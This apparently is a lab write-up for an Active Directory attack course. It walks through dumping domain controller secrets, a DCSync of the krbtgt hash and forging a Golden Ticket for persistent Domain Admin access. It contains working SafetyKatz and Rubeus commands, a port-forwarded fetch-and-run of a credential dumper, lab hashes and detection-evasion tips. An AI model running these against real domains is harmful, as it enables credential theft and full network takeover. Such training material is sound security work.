# LO8 — DCSync & Golden Ticket

**Category:** Kerberos Attacks / Persistence
**Tools:** SafetyKatz, Rubeus, Loader.exe
**Target:** `dcorp-dc` (Domain Controller)

---

## 🎯 Objective

1. Extract secrets from the `dollarcorp` domain controller
2. Use the `krbtgt` account hash to forge a Golden Ticket
3. Use the Golden Ticket to gain Domain Admin privileges from any machine

---

## 💡 Concept

A **Golden Ticket** is a forged TGT (Ticket Granting Ticket) signed with the `krbtgt` account's hash. Since it's valid, the KDC will issue legitimate TGS tickets for any service, effectively granting DA-level access indefinitely.

**Required:** `krbtgt` hash + Domain SID

---

## 📋 Steps

### Step 1: Extract Secrets from the DC (as DA)

First, get a shell/session on the DC (requires DA privileges). Then dump credentials using SafetyKatz via Loader:

```powershell
# From student VM — use svcadmin TGT to access DC
winrs -r:dcorp-dc.dollarcorp.moneycorp.local cmd

# Or run remotely via Loader (port forwarding required)
# On DC, set up port forwarding to pull SafetyKatz from student VM
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=172.16.100.201

C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe sekurlsa::evasive-keys exit
```

**Key hashes from the DC:**

| Account | AES256 | RC4/NTLM |
|---------|--------|----------|
| `krbtgt` | `4e9815869d2090ccfca61c1fe0d23986ef02d7353f8b...` | `4976...` |
| `dcorp-dc$` | `90847a186c2341d...` | `a11561fff30217b2a30931b21b7b4da0` |
| `Administrator` | *(see dump output)* | *(see dump output)* |

### Step 2: DCSync Attack (Alternative — No Shell Needed on DC)

```powershell
# Run from student VM (requires Replication rights — DA has them)
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-dcsync /user:dcorp\krbtgt" "exit"
```

### Step 3: Forge a Golden Ticket

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-golden ^
  /aes256:<KRBTGT_AES256> ^
  /sid:S-1-5-21-719815819-3726368948-3917688648 ^
  /ldap ^
  /user:Administrator ^
  /domain:dollarcorp.moneycorp.local ^
  /ptt
```

> The `/ldap` flag queries the DC to auto-fill user details (groups, etc.) for a realistic ticket.

### Step 4: Verify the Golden Ticket

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args klist
```

### Step 5: Confirm DA Access

```powershell
winrs -r:dcorp-dc.dollarcorp.moneycorp.local cmd
whoami
# → dollarcorp\Administrator (or any DA account)
```

---

## 📌 Key Findings

| Item | Value |
|------|-------|
| `krbtgt` RC4 | *(from DCSync output)* |
| Domain SID | `S-1-5-21-719815819-3726368948-3917688648` |
| Golden Ticket validity | Default 10 years (fully forged) |
| Rubeus flag | `evasive-golden` (OPSEC-safe variant) |
| Service for WinRM access via Silver Ticket | **`http`** |

> **OPSEC Note:** Golden Tickets using AES256 are harder to detect than RC4. Use `/aes256` wherever possible.
